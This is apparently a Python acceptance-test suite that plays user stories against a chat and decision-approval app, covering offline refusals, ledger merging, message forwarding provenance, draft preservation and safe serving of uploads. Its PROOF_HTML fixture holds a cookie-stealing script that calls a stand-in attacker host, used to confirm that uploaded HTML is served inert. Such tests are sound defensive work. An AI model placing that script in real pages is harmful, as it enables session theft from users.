import argparse
import json
import pathlib
import re
import sys
import tempfile
import time
import zlib
from collections.abc import Callable, Sequence
from dataclasses import dataclass, field

import verification_contract as vc
from browser_surface import browser_command
from oracle import Session, card_views, decisions, find_card, find_message, ledger_for, local_seat, thread_messages
from real_target import RealTarget
from reference_target import ReferenceTarget
from verification_contract import CAPTAIN, JSON, SEAT_A, SEAT_B, SEAT_C, Op, Reply, SystemUnderTest
from wire_target import WireConfig, WireTarget, config_from_json


def png_chunk(kind: bytes, data: bytes) -> bytes:
    return len(data).to_bytes(4, "big") + kind + data + zlib.crc32(kind + data).to_bytes(4, "big")


HERE = pathlib.Path(__file__).resolve().parent
MODES = ("local", "hosted")
BROWSERS = ("chromium", "webkit")
VIEWPORTS: dict[str, JSON] = {"laptop": [1440, 900], "tablet": [768, 1024], "phone": [390, 844]}
PNG = b"".join(
    (
        b"\x89PNG\r\n\x1a\n",
        png_chunk(b"IHDR", bytes((0, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0))),
        png_chunk(b"IDAT", zlib.compress(b"\x00\xff\x00\x00")),
        png_chunk(b"IEND", b""),
    )
)
DRAFT = "Line one with accents: caf\u00e9 na\u00efve\nline two\twith a tab\n\u6700\u5f8c\u306e\u884c"
MADE_UP_QUOTE = "a quote the seat made up"
OFFLINE_COPY = (
    r" is offline\. (?:Decisions offline since|Last heard|Checked at) \d{1,2}:\d\d(?: [AP]M)?\. No approval sent\."
)
STAMP_KEYS = {"seatId", "messageId", "from", "at", "textSha256"}
PROOF_HTML = (
    "<!doctype html><html><head>"
    '<meta http-equiv="refresh" content="0;url=refreshed-by-the-proof">'
    "</head><body><h1>Proof</h1>"
    "<script>window.__pwned = true; document.documentElement.setAttribute('data-pwned', 'script');"
    "fetch('https://attacker.example.test/steal?c=' + document.cookie)</script>"
    "</body></html>"
)


@dataclass(frozen=True)
class Check:
    name: str
    ok: bool
    detail: str


@dataclass
class StoryRun:
    session: Session
    checks: list[Check] = field(default_factory=list)

    @property
    def seen(self) -> dict[str, JSON]:
        return self.session.observation

    def do(self, op: Op) -> Reply:
        return self.session.run(op)

    def check(self, name: str, ok: bool, detail: object = "") -> None:
        self.checks.append(Check(name, ok, "" if ok else str(detail)[:400]))


@dataclass(frozen=True)
class Story:
    story_id: int
    name: str
    slug: str
    required: tuple[str, ...]
    play: Callable[[StoryRun], None]


def captain(kind: str, **fields: JSON) -> Op:
    return {"op": kind, "actor": CAPTAIN, **fields}


def control(kind: str, **fields: JSON) -> Op:
    return {"op": kind, **fields}


def ui(action: str, device: str, **fields: JSON) -> Op:
    return {"op": "ui", "action": action, "device": device, **fields}


def link(run: StoryRun, fleet: str, state: str) -> Reply:
    return run.do(control("machine_link", machine_uid=f"$uid:{fleet}", fleet=fleet, state=state))


def take_offline(run: StoryRun, fleet: str) -> None:
    link(run, fleet, "offline")
    if fleet_state(run, fleet) != "offline":
        run.do(control("clock_advance", seconds=11))


def refused(reply: Reply) -> bool:
    return 400 <= reply.status < 500


def unauthorized(reply: Reply) -> bool:
    return reply.status in (401, 403)


def signed_channels(run: StoryRun) -> frozenset[str]:
    hosted = vc.dig(run.seen.get("meta"), "oneWayPolicy") == "signed-hosted"
    return frozenset({"uplink"}) if hosted else vc.DETERMINISTIC_CHANNELS


def machine_label(run: StoryRun, fleet: str) -> str:
    uid = ledger_for(run.seen, fleet).get("machineUid")
    machines = [vc.as_dict(machine) for machine in vc.as_list(vc.dig(run.seen.get("meta"), "machines"))]
    return next((vc.as_str(machine.get("label")) for machine in machines if machine.get("machineUid") == uid), "")


def fleet_state(run: StoryRun, fleet: str) -> str:
    return vc.as_str(ledger_for(run.seen, fleet).get("ledgerState"))


def fleet_seq(run: StoryRun, fleet: str) -> int:
    return vc.as_int(ledger_for(run.seen, fleet).get("seq"))


def docket_of(reply: Reply) -> dict[str, JSON]:
    return vc.as_dict(reply.body.get("docket"))


def thread_of(run: StoryRun, seat: str) -> dict[str, JSON]:
    return vc.as_dict(vc.dig(run.seen.get("threads"), seat))


def alerts(run: StoryRun, seat: str) -> list[str]:
    return [vc.as_str(vc.as_dict(alert).get("kind")) for alert in vc.as_list(thread_of(run, seat).get("health"))]


def states_of(run: StoryRun, seat: str) -> dict[str, str]:
    return {
        vc.as_str(message.get("id")): vc.as_str(message.get("state"))
        for message in thread_messages(run.seen, seat)
        if message.get("sender") == CAPTAIN
    }


def send(run: StoryRun, seat: str, client_id: str, text: str) -> str:
    sent = run.do(captain("chat_send", seat=seat, client_id=client_id, text=text))
    return vc.as_str(sent.body.get("msg_id"))


def send_at_the_pace_the_home_allows(run: StoryRun, seat: str, client_id: str, text: str) -> str:
    message = captain("chat_send", seat=seat, client_id=client_id, text=text)
    sent = run.do(message)
    if (sent.status, sent.code) == (429, "rate"):
        run.do(control("clock_advance", seconds=vc.SEND_WINDOW))
        sent = run.do(message)
    return vc.as_str(sent.body.get("msg_id"))


def phone_decision(run: StoryRun) -> None:
    take_offline(run, vc.FLEET_SIDE)
    run.check("laptop_ledger_reported_offline", fleet_state(run, vc.FLEET_SIDE) == "offline", fleet_state(run, "side"))
    run.check("devbox_ledger_current", fleet_state(run, vc.FLEET_MAIN) == "current", fleet_state(run, "main"))
    side_seq = fleet_seq(run, vc.FLEET_SIDE)
    opened = run.do(ui("open_docket", "phone", card_id="$card:main:a43", viewport=[390, 844]))
    layout = vc.as_dict(docket_of(opened).get("layout"))
    single = layout.get("columns") == 1 and layout.get("overflow_x") is False
    run.check("phone_single_column_no_overflow", single, layout)
    run.check("phone_touch_targets_44px", vc.as_int(layout.get("min_touch_px")) >= 44, layout)
    run.check("phone_composer_17px", vc.as_int(layout.get("composer_font_px")) >= 17, layout)
    run.do(ui("choose", "phone", card_id="$card:main:a43", option_key="A"))
    tap = run.do(ui("tap_primary", "phone", card_id="$card:main:a43", request_key="story1-decision"))
    run.check("two_way_decision_applied_in_one_tap", tap.code == "applied", tap.code)
    run.check("docket_left_queue", find_card(run.seen, vc.FLEET_MAIN, "a43") is None)
    made = [decision for decision in decisions(run.seen) if decision.ask_id == "a43"]
    signed = len(made) == 1 and made[0].by in signed_channels(run)
    run.check("decision_recorded_by_signed_uplink", signed, made)
    untouched = fleet_seq(run, vc.FLEET_SIDE) == side_seq and fleet_state(run, vc.FLEET_SIDE) == "offline"
    run.check("sleeping_laptop_fleet_untouched", untouched, fleet_state(run, vc.FLEET_SIDE))


def quote_reply_with_image(run: StoryRun) -> None:
    question = send(run, SEAT_C, "story2-question", "Which chart regressed?")
    run.do(control("waiter_arm", seat=SEAT_C, pid=5201))
    run.do(control("runtime_turn", seat=SEAT_C))
    upload: Op = {"op": "media_put", "actor": SEAT_C, "name": "chart.png", "declared_mime": "image/png"}
    stored = run.do({**upload, "content_hex": PNG.hex()})
    sha = vc.as_str(stored.body.get("sha256"))
    reply: Op = {
        "op": "seat_reply",
        "actor": SEAT_C,
        "seat": SEAT_C,
        "client_id": "story2-reply",
        "text": "This one, see the attached chart.",
        "quote": {"msg_id": question},
        "attachments": [sha],
        "answers": [question],
    }
    run.check("quote_reply_accepted", run.do(reply).accepted)
    last = thread_messages(run.seen, SEAT_C)[-1] if thread_messages(run.seen, SEAT_C) else {}
    quote = vc.as_dict(last.get("quote"))
    exact = (quote.get("msg_id"), quote.get("text")) == (question, "Which chart regressed?")
    run.check("reply_quotes_exact_original", exact, quote)
    run.check("reply_carries_image_attachment", last.get("attachments") == [sha], last.get("attachments"))
    image = run.do(captain("media_get", sha256=sha))
    typed = (
        image.headers.get("content-type") == "image/png" and image.headers.get("x-content-type-options") == "nosniff"
    )
    run.check("image_served_as_png_nosniff", image.status == 200 and typed, image.headers)
    run.check("image_bytes_match_digest", image.body.get("sha256") == sha, image.body.get("sha256"))
    chat = run.do(ui("open_chat", "laptop", seat=SEAT_C, viewport=[1440, 900]))
    shown = vc.as_dict(vc.as_list(chat.body.get("messages"))[-1]) if vc.as_list(chat.body.get("messages")) else {}
    quoted = vc.as_dict(shown.get("quote")).get("text") == "Which chart regressed?"
    drawn = quoted and shown.get("images") == [sha]
    run.check("thread_renders_quote_and_inline_image", drawn, shown)
    run.check("quote_reply_clears_owed", thread_of(run, SEAT_C).get("owed") == [], thread_of(run, SEAT_C).get("owed"))
    stray = run.do({**reply, "client_id": "story2-stray", "attachments": ["$absent:image"]})
    run.check("ungranted_attachment_refused", refused(stray) or not said(run, stray).get("attachments"), stray)
    unknown = run.do({**reply, "client_id": "story2-unknown", "quote": {"msg_id": "m-9999"}})
    run.check("unknown_quote_refused", refused(unknown) or said(run, unknown).get("quote") is None, unknown)
    invented: JSON = {"msg_id": question, "text": MADE_UP_QUOTE}
    fake = run.do({**reply, "client_id": "story2-fake", "quote": invented})
    shown_quote = vc.as_dict(said(run, fake).get("quote")).get("text")
    run.check("made_up_quote_never_shown", refused(fake) or shown_quote != MADE_UP_QUOTE, shown_quote)


def said(run: StoryRun, reply: Reply) -> dict[str, JSON]:
    return find_message(run.seen, SEAT_C, reply.body.get("msg_id")) or {}


def forward_proof(run: StoryRun) -> None:
    card = find_card(run.seen, vc.FLEET_MAIN, "a42")
    sha = card.proofs[0] if card is not None and card.proofs else ""
    commander = card.commander if card is not None else SEAT_A
    ask_key = card.ask_key if card is not None else ""
    fetched = run.do(captain("web_fetch_proof", ask_key=ask_key, proof_sha256=sha, request_key="story3-fetch"))
    run.check("proof_fetched_to_home", fetched.code == "applied", fetched)
    before = run.do({"op": "media_probe", "actor": SEAT_C, "sha256": sha})
    run.check("destination_blocked_before_forward", before.status == 404, before.status)
    text = "Please review this proof."
    shared = run.do(captain("chat_send", seat=commander, client_id="story3-share", text=text, attachments=[sha]))
    run.check("proof_shared_with_commander", shared.accepted and shared.body.get("attachments") == [sha], shared)
    source_id = vc.as_str(shared.body.get("msg_id"))
    forward = captain("chat_forward", to_seat=SEAT_C, from_seat=commander, msg_id=source_id, client_id="story3-forward")
    sent = run.do(forward)
    run.check("forward_accepted", sent.accepted, sent.code)
    stamp = vc.as_dict(sent.body.get("forwardedFrom"))
    source = find_message(run.seen, commander, source_id) or {}
    run.check("provenance_names_origin", stamp == vc.forward_stamp(commander, source), stamp)
    derived = set(stamp) == STAMP_KEYS and stamp.get("textSha256") == vc.text_sha256(text)
    run.check("provenance_is_server_derived", derived and stamp.get("from") == CAPTAIN, stamp)
    landed = [message for message in thread_messages(run.seen, SEAT_C) if message.get("id") == sent.body.get("msg_id")]
    whole = len(landed) == 1 and landed[0].get("forwardedFrom") == stamp and landed[0].get("attachments") == [sha]
    run.check("destination_seat_receives_forward", whole and landed[0].get("text") == text, landed)
    after = run.do({"op": "media_probe", "actor": SEAT_C, "sha256": sha})
    run.check("destination_realm_granted", after.status == 200, after.status)
    other = run.do({"op": "media_probe", "actor": SEAT_B, "sha256": sha})
    run.check("unrelated_realm_still_refused", other.status == 404, other.status)
    again = run.do(forward)
    kept = [message for message in thread_messages(run.seen, SEAT_C) if message.get("forwardedFrom") is not None]
    same = (again.body.get("forwardedFrom"), again.body.get("msg_id")) == (stamp, sent.body.get("msg_id"))
    run.check("provenance_immutable_on_retry", same and len(kept) == 1 and kept[0].get("forwardedFrom") == stamp, again)
    claim: JSON = {**stamp, "seatId": SEAT_B, "from": "bot"}
    forged = run.do({**forward, "client_id": "story3-claim", "forwardedFrom": claim})
    lone = [message for message in thread_messages(run.seen, SEAT_C) if message.get("forwardedFrom") is not None]
    run.check("client_written_provenance_refused", refused(forged) and len(lone) == 1, forged)
    seat = run.do({**forward, "actor": SEAT_C, "client_id": "story3-forged"})
    run.check("seat_cannot_forge_forward", unauthorized(seat), seat.status)
    notes: Op = {"op": "media_put", "actor": SEAT_B, "name": "story3-notes.txt", "declared_mime": "text/plain"}
    private = vc.as_str(run.do({**notes, "content": "working notes of another seat"}).body.get("sha256"))
    lift = captain("chat_send", seat=SEAT_C, client_id="story3-lift", text="See these notes.", attachments=[private])
    lifted = run.do(lift)
    reached = run.do({"op": "media_probe", "actor": SEAT_C, "sha256": private})
    run.check("other_seat_file_not_attached", bool(private) and refused(lifted) and reached.status == 404, lifted)


def multi_select_copy(run: StoryRun) -> None:
    first = send(run, SEAT_C, "story4-one", "First line with **bold** text")
    second = send(run, SEAT_C, "story4-two", "Second line, not selected")
    third = send(run, SEAT_C, "story4-three", "Third line: caf\u00e9 \u2713")
    before = states_of(run, SEAT_C)
    run.do(ui("open_chat", "laptop", seat=SEAT_C, viewport=[1440, 900]))
    picked = run.do(ui("select_messages", "laptop", seat=SEAT_C, msg_ids=[third, first]))
    run.check("selection_count_reported", picked.body.get("count") == 2, picked.body)
    copied = run.do(ui("copy_selection", "laptop"))
    clipboard = vc.as_str(copied.body.get("clipboard"))
    head, tail = clipboard.find("First line with"), clipboard.find("Third line: caf\u00e9 \u2713")
    run.check("copies_selected_messages_in_thread_order", 0 <= head < tail, clipboard)
    run.check("copy_excludes_unselected", "Second line" not in clipboard and second not in clipboard, clipboard)
    run.check("copy_changes_no_receipts", states_of(run, SEAT_C) == before, states_of(run, SEAT_C))
    stray = run.do(ui("select_messages", "laptop", seat=SEAT_C, msg_ids=["m-9999"]))
    run.check("unknown_selection_refused", stray.status == 400, stray.status)


def waiter_recovery(run: StoryRun) -> None:
    run.do(control("waiter_arm", seat=SEAT_A, pid=5101))
    send(run, SEAT_A, "story5-one", "Status please")
    run.do(control("runtime_turn", seat=SEAT_A))
    run.do(control("waiter_kill", seat=SEAT_A))
    second = send(run, SEAT_A, "story5-two", "Are you there?")
    run.check(
        "no_false_delivery_while_waiter_dead", states_of(run, SEAT_A).get(second) == "sent", states_of(run, SEAT_A)
    )
    down = [vc.as_dict(alert) for alert in vc.as_list(thread_of(run, SEAT_A).get("health"))]
    recovery = [vc.as_str(alert.get("recovery")) for alert in down if alert.get("kind") == "waiter_down"]
    named = len(recovery) == 1 and recovery[0].startswith("qd seat arm") and SEAT_A in recovery[0]
    run.check("waiter_down_alert_with_recovery_command", named, down)
    run.do(control("clock_advance", seconds=61))
    run.check("not_delivered_alert_after_60s", "not_delivered" in alerts(run, SEAT_A), alerts(run, SEAT_A))
    run.do(control("watchdog_tick", fleet=vc.FLEET_MAIN))
    copied = run.do(ui("copy_recovery", "laptop", seat=SEAT_A, viewport=VIEWPORTS["laptop"]))
    exact = named and copied.body.get("clipboard") == recovery[0] == f"qd seat arm --seat {SEAT_A}"
    run.check("recovery_command_copied_from_waiter_down_banner", exact, copied.to_json())
    run.check("copy_confirmed_on_the_button", copied.body.get("confirmation") == "Copied", copied.to_json())
    rearm = run.do(control("waiter_arm", seat=SEAT_A, pid=5102))
    holders = local_seat(run.seen, SEAT_A).get("holders")
    run.check("rearm_restores_single_holder", rearm.code == "armed" and holders == [5102], holders)
    wake = run.do(control("waiter_wake", seat=SEAT_A))
    run.check("wake_is_count_only", wake.body.get("line") == "qd: 1 new (1 urgent)", wake.body)
    delivered = states_of(run, SEAT_A).get(second) == "delivered"
    run.check("message_delivered_after_recovery", delivered, states_of(run, SEAT_A))
    turn = run.do(control("runtime_turn", seat=SEAT_A))
    read = turn.body.get("read") == [second] and states_of(run, SEAT_A).get(second) == "read"
    run.check("message_read_after_recovery", read, turn.body)
    spool = vc.strings(local_seat(run.seen, SEAT_A).get("spool"))
    whole = len(states_of(run, SEAT_A)) == 2 and len(spool) == len(set(spool))
    run.check("nothing_lost_nothing_duplicated", whole, spool)
    quiet = not {"waiter_down", "not_delivered"} & set(alerts(run, SEAT_A))
    run.check("alerts_clear_after_recovery", quiet, alerts(run, SEAT_A))
    extra = run.do(control("waiter_arm", seat=SEAT_A, pid=5103))
    run.check("second_waiter_refused", extra.code == "already_armed", extra.code)


def offline_refusal(run: StoryRun) -> None:
    card = find_card(run.seen, vc.FLEET_MAIN, "a43")
    card_id = card.card_id if card is not None else ""
    note = "Hold until the 15:00 deploy window\nsecond line \u2713"
    run.do(ui("open_docket", "phone", card_id=card_id, viewport=VIEWPORTS["phone"]))
    run.do(ui("type_draft", "phone", card_id=card_id, text=note))
    picked = docket_of(run.do(ui("choose", "phone", card_id=card_id, option_key="A")))
    ready = picked.get("chosen") == "A" and vc.dig(picked, "primary", "enabled") is True
    run.check("choice_arms_primary_while_online", ready, picked)
    take_offline(run, vc.FLEET_MAIN)
    docket = docket_of(run.do(ui("refresh", "phone", card_id=card_id)))
    choices = [vc.as_dict(choice) for choice in vc.as_list(docket.get("options"))]
    dead = bool(choices) and not any(choice.get("enabled") for choice in choices)
    guarded = docket.get("chosen") == "A" and vc.dig(docket, "primary", "enabled") is False
    run.check("all_hold_actions_disabled", dead and guarded, docket)
    banner = vc.as_str(docket.get("banner"))
    place = f"HOLDS DISABLED \u00b7 {machine_label(run, vc.FLEET_MAIN)}/{vc.FLEET_MAIN}"
    copy = re.escape(place) + OFFLINE_COPY
    run.check("offline_copy_names_machine_and_no_approval", re.fullmatch(copy, banner) is not None, banner)
    run.check("draft_preserved_offline", docket.get("draft") == note, docket.get("draft"))
    click = run.do(ui("choose", "phone", card_id=card_id, option_key="B"))
    run.check("disabled_choice_refuses_click", click.status == 409, click.status)
    tap = run.do(ui("tap_primary", "phone", card_id=card_id, request_key="story6-tap"))
    run.check("offline_primary_tap_refused", (tap.status, tap.code) == (409, "disabled"), tap)
    answer = captain(
        "web_answer",
        card_id=card_id,
        rev=card.rev if card is not None else 0,
        offer_hash=card.offer if card is not None else "",
        option_key="A",
        request_key="story6-answer",
    )
    late = run.do(answer)
    run.check("server_refuses_ledger_not_current", (late.status, late.code) == (409, "ledger_not_current"), late)
    ask_key = card.ask_key if card is not None else ""
    rank = run.do(captain("web_rank", ask_key=ask_key, captain_rank=2, request_key="story6-rank"))
    run.check("rank_edit_refused_offline", (rank.status, rank.code) == (409, "ledger_not_current"), rank)
    pending = vc.dig(run.seen.get("local"), "pending")
    run.check("no_approval_banked", pending == {} and not decisions(run.seen), pending)
    chat = run.do(captain("chat_send", seat=SEAT_A, client_id="story6-chat", text="Chat still works"))
    run.check("chat_stays_usable", chat.accepted, chat.code)
    link(run, vc.FLEET_MAIN, "connected")
    still_open = find_card(run.seen, vc.FLEET_MAIN, "a43") is not None and not decisions(run.seen)
    run.check("nothing_applied_after_reconnect", still_open, decisions(run.seen))
    back = docket_of(run.do(ui("refresh", "phone", card_id=card_id)))
    alive = all(vc.as_dict(choice).get("enabled") for choice in vc.as_list(back.get("options")))
    run.check("draft_survives_reconnect", alive and back.get("draft") == note and back.get("banner") is None, back)


def ledger_merge(run: StoryRun) -> None:
    machines = {
        vc.as_str(vc.as_dict(machine).get("machineUid")): [
            vc.as_str(vc.as_dict(ledger).get("ledgerState"))
            for ledger in vc.as_list(vc.as_dict(machine).get("ledgers"))
        ]
        for machine in vc.as_list(vc.dig(run.seen.get("meta"), "machines"))
    }
    both = len(machines) == 2 and all(states == ["current"] for states in machines.values())
    run.check("both_machines_listed_with_ledgers", both, machines)
    cards = [vc.as_dict(card) for card in vc.as_list(vc.dig(run.seen.get("fleets"), "cards"))]
    ids = [vc.as_str(card.get("id")) for card in cards]
    spaced = all(
        card.get("id")
        == vc.global_card_id(
            vc.as_str(vc.dig(card.get("origin"), "ledgerId")),
            vc.as_int(card.get("epoch")),
            vc.as_str(vc.dig(card.get("origin"), "rawCardId")),
        )
        for card in cards
    )
    run.check("global_card_ids_namespaced", len(cards) == 3 and spaced, ids)
    raws = [vc.dig(card.get("origin"), "rawCardId") for card in cards]
    run.check("same_raw_card_id_no_collision", len(set(raws)) == 2 and len(set(ids)) == 3, ids)
    queue = [vc.as_dict(entry) for entry in vc.as_list(vc.dig(run.seen.get("fleets"), "queue"))]
    ordered = len(queue) == 3 and queue == sorted(queue, key=vc.queue_key)
    run.check("combined_queue_sorted_by_tuple", ordered, [entry.get("cardId") for entry in queue])
    push: Op = {
        "op": "snapshot_push",
        "actor": "$machine:side",
        "session_nonce": "$session:side",
        "snapshot": {"$snapshot": vc.FLEET_SIDE, "seq_delta": 1},
    }
    run.check("owner_snapshot_accepted", run.do(push).code == "advance")
    link(run, vc.FLEET_SIDE, "silent")
    run.do(control("clock_advance", seconds=60))
    honest = (fleet_state(run, vc.FLEET_SIDE), fleet_state(run, vc.FLEET_MAIN)) == ("stale", "current")
    run.check("stale_ledger_reported_per_ledger", honest, fleet_state(run, vc.FLEET_SIDE))
    run.do(control("clock_advance", seconds=130))
    apart = (fleet_state(run, vc.FLEET_SIDE), fleet_state(run, vc.FLEET_MAIN)) == ("offline", "current")
    run.check("offline_ledger_does_not_block_sibling", apart, fleet_state(run, vc.FLEET_SIDE))
    counts = {
        vc.as_str(vc.as_dict(ledger).get("fleet")): vc.as_int(vc.as_dict(ledger).get("actionableCount"))
        for machine in vc.as_list(vc.dig(run.seen.get("meta"), "machines"))
        for ledger in vc.as_list(vc.as_dict(machine).get("ledgers"))
    }
    open_main = sum(1 for view in card_views(run.seen) if view.fleet == vc.FLEET_MAIN)
    run.check("actionable_count_only_from_current_ledgers", counts == {"main": open_main, "side": 0}, counts)
    side = find_card(run.seen, vc.FLEET_SIDE, "a42")
    stale = captain(
        "web_answer",
        card_id=side.card_id if side is not None else "",
        rev=side.rev if side is not None else 0,
        offer_hash=side.offer if side is not None else "",
        option_key="A",
        request_key="story7-side",
    )
    late = run.do(stale)
    run.check("non_current_ledger_refuses_writes", (late.status, late.code) == (409, "ledger_not_current"), late)
    main = find_card(run.seen, vc.FLEET_MAIN, "a43")
    live = captain(
        "web_answer",
        card_id=main.card_id if main is not None else "",
        rev=main.rev if main is not None else 0,
        offer_hash=main.offer if main is not None else "",
        option_key="B",
        request_key="story7-main",
    )
    run.check("current_sibling_accepts_writes", run.do(live).code == "applied")
    claim: Op = {
        "op": "snapshot_push",
        "actor": "$machine:main",
        "session_nonce": "story7-claim",
        "snapshot": {"$snapshot": vc.FLEET_SIDE, "seq_delta": 5},
    }
    twice = run.do(claim)
    flagged = twice.code == "claimed_twice" and fleet_state(run, vc.FLEET_SIDE) == "claimed_twice"
    run.check("second_claim_flagged_claimed_twice", flagged and not twice.accepted, twice)
    link(run, vc.FLEET_SIDE, "connected")
    run.do(control("clock_advance", seconds=3600))
    run.check("claimed_twice_never_clears_on_timeout", fleet_state(run, vc.FLEET_SIDE) == "claimed_twice")
    run.check("claim_conflict_isolated_to_one_ledger", fleet_state(run, vc.FLEET_MAIN) == "current")


def theme_surface(run: StoryRun, device: str) -> dict[str, JSON]:
    return run.do(ui("theme_controls", device, viewport=VIEWPORTS[device])).body


def theme_only_in_settings(surface: dict[str, JSON]) -> bool:
    return (
        sorted(vc.strings(surface.get("settings"))) == sorted(vc.THEMES)
        and surface.get("main_ui_toggles") == 0
        and surface.get("views_scanned") == list(vc.MAIN_VIEWS)
    )


def theme_choice(run: StoryRun) -> None:
    surfaces: dict[str, JSON] = {device: theme_surface(run, device) for device in VIEWPORTS}
    only = all(theme_only_in_settings(vc.as_dict(surface)) for surface in surfaces.values())
    run.check("theme_toggle_only_in_settings", only, surfaces)
    saved = run.do(captain("settings_put", theme="dark"))
    run.check("dark_choice_saved", saved.accepted and saved.body.get("theme") == "dark", saved.body)
    phone = run.do(captain("settings_get"))
    run.check("theme_follows_to_second_device", phone.body.get("theme") == "dark", phone.body)
    later = vc.dig(run.do(captain("meta")).body, "preferences", "theme")
    run.check("theme_kept_across_sessions", later == "dark", later)
    drawn: dict[str, JSON] = {device: theme_surface(run, device).get("applied") for device in ("tablet", "phone")}
    run.check("second_device_renders_saved_theme", drawn == {"tablet": "dark", "phone": "dark"}, drawn)
    odd = run.do(captain("settings_put", theme="neon"))
    run.check("unknown_theme_refused", odd.status == 400 and run.seen.get("theme") == "dark", odd.status)
    seat = run.do({"op": "settings_put", "actor": SEAT_C, "theme": "light"})
    run.check("only_captain_changes_theme", unauthorized(seat) and run.seen.get("theme") == "dark", seat.status)
    run.do(captain("settings_put", theme="light"))
    round_trip = run.do(captain("settings_get")).body.get("theme") == "light"
    run.check("light_choice_round_trips", round_trip and run.seen.get("theme") == "light", run.seen.get("theme"))


def stale_two_tap(run: StoryRun) -> None:
    card = find_card(run.seen, vc.FLEET_MAIN, "a42")
    card_id = card.card_id if card is not None else ""
    rev = card.rev if card is not None else 0
    effect = card.effect if card is not None else ""
    note = "Deploy only after the backup finishes"
    fresh_line = "Re-ran migrations on the staging copy"
    run.do(ui("open_docket", "phone", card_id=card_id, viewport=[390, 844]))
    run.do(ui("leave_docket", "phone"))
    viewed = docket_of(run.do(ui("enter_docket", "phone", card_id=card_id)))
    calm = [vc.as_dict(line).get("bar_px") for line in vc.as_list(viewed.get("what_changed"))]
    run.check("viewed_revision_shows_no_bars", bool(calm) and set(calm) == {0}, calm)
    run.do(ui("type_draft", "phone", card_id=card_id, text=note))
    run.do(ui("choose", "phone", card_id=card_id, option_key="A"))
    first = run.do(ui("tap_primary", "phone", card_id=card_id, request_key="story9-first"))
    warned = first.code == "armed" and bool(effect) and effect in vc.as_str(first.body.get("warning"))
    run.check("tap_one_arms_with_effect_warning", warned, first.body)
    run.check("tap_one_sends_nothing", not decisions(run.seen) and find_card(run.seen, "main", "a42") is not None)
    run.do(ui("hold_reads", "phone"))
    run.do(control("card_rotate", ledger="$ledger:main", ask_id="a42", what_changed=[fresh_line]))
    second = run.do(ui("tap_primary", "phone", card_id=card_id, request_key="story9-first"))
    run.check("tap_two_gets_409_hold_superseded", (second.status, second.code) == (409, "hold_superseded"), second)
    run.check("conflict_names_current_rev", second.body.get("current_rev") == rev + 1, second.body.get("current_rev"))
    docket = docket_of(second)
    bars = {
        vc.as_str(vc.as_dict(line).get("text")): vc.as_dict(line).get("bar_px")
        for line in vc.as_list(docket.get("what_changed"))
    }
    marked = fresh_line in bars and set(bars.values()) == {2}
    run.check("changed_bullets_show_2px_bars", docket.get("rev") == rev + 1 and marked, bars)
    run.check("tap_one_disarmed", docket.get("armed") is False, docket.get("armed"))
    run.check("choice_cleared", docket.get("chosen") is None, docket.get("chosen"))
    run.check("draft_preserved_on_conflict", docket.get("draft") == note, docket.get("draft"))
    run.check("nothing_applied_on_conflict", not decisions(run.seen), decisions(run.seen))
    run.do(ui("choose", "phone", card_id=card_id, option_key="A"))
    rearm = run.do(ui("tap_primary", "phone", card_id=card_id, request_key="story9-second"))
    run.check("new_rev_requires_fresh_two_taps", rearm.code == "armed" and not decisions(run.seen), rearm.code)
    run.do(ui("idle", "phone", seconds=6))
    lapsed = run.do(ui("tap_primary", "phone", card_id=card_id, request_key="story9-second"))
    run.check("arming_lapses_after_5s", lapsed.code == "armed" and not decisions(run.seen), lapsed.code)
    final = run.do(ui("tap_primary", "phone", card_id=card_id, request_key="story9-second"))
    made = [decision for decision in decisions(run.seen) if decision.ask_id == "a42"]
    channel = len(made) == 1 and made[0].door == "one_way" and made[0].by in signed_channels(run)
    run.check("fresh_two_taps_apply_through_signed_channel", final.code == "applied" and channel, made)


def draft_under_flood(run: StoryRun) -> None:
    run.do(control("waiter_arm", seat=SEAT_A, pid=5301))
    held = run.do(control("runtime_turn", seat=SEAT_A, draft=DRAFT))
    run.check("turn_held_while_human_drafts", held.code == "held" and held.body.get("offered") == [], held.body)
    sent = [
        send_at_the_pace_the_home_allows(run, SEAT_A, f"story10-{index:02d}", f"flood {index:02d}")
        for index in range(50)
    ]
    wake = run.do(control("waiter_wake", seat=SEAT_A))
    run.check("wake_line_count_only", wake.body.get("line") == "qd: 50 new (50 urgent)", wake.body)
    again = run.do(control("runtime_turn", seat=SEAT_A))
    same = again.code == "held" and vc.as_str(again.body.get("draft")).encode() == DRAFT.encode()
    run.check("draft_bytes_identical_under_flood", same, again.body.get("draft"))
    states = states_of(run, SEAT_A)
    run.check("flood_delivered_not_read", [states.get(msg_id) for msg_id in sent] == ["delivered"] * 50, states)
    turn = run.do(control("runtime_turn", seat=SEAT_A, submit=True))
    run.check("zero_spliced_chars", turn.body.get("submitted") == DRAFT, turn.body.get("submitted"))
    typed = vc.as_int(turn.body.get("pty_writes"), -1) + vc.as_int(local_seat(run.seen, SEAT_A).get("pty_writes"), -1)
    run.check("zero_pty_typing", typed == 0, typed)
    run.check("every_message_offered_once", turn.body.get("offered") == sent, turn.body.get("offered"))
    states = states_of(run, SEAT_A)
    run.check("receipts_reach_read", [states.get(msg_id) for msg_id in sent] == ["read"] * 50, states)
    regress = [finding.signature for finding in run.session.findings if finding.invariant.startswith("receipts")]
    run.check("receipts_never_regress", not regress, regress)
    run.check(
        "read_does_not_clear_owed", thread_of(run, SEAT_A).get("owed") == sent, thread_of(run, SEAT_A).get("owed")
    )
    vague: Op = {"op": "seat_reply", "actor": SEAT_A, "seat": SEAT_A, "client_id": "story10-ack", "text": "ack"}
    run.do({**vague, "answers": []})
    run.check("unnamed_reply_does_not_clear_owed", thread_of(run, SEAT_A).get("owed") == sent)
    auto = run.do({**vague, "client_id": "story10-auto"})
    unclear = auto.body.get("answers") == [] and thread_of(run, SEAT_A).get("owed") == sent
    run.check("ambiguous_auto_answer_clears_nothing", unclear, auto.body)
    run.do({**vague, "client_id": "story10-answer", "text": "Answering the first one", "answers": [sent[0]]})
    run.check("answering_reply_clears_only_named_id", thread_of(run, SEAT_A).get("owed") == sent[1:])


def inert_proof(run: StoryRun) -> None:
    upload: Op = {"op": "media_put", "actor": SEAT_A, "name": "proof.html", "declared_mime": "text/html"}
    stored = run.do({**upload, "content": PROOF_HTML})
    sha = vc.as_str(stored.body.get("sha256"))
    served = run.do(captain("media_get", sha256=sha))
    problems = vc.inert_html_problems(served.headers)
    run.check("html_served_with_inert_csp", served.status == 200 and not problems, problems)
    directives = vc.csp_directives(served.headers.get("content-security-policy", ""))
    scripts_off = directives.get("script-src") == ["'none'"] and directives.get("sandbox") == []
    run.check("csp_names_script_src_none_and_sandbox", scripts_off, directives)
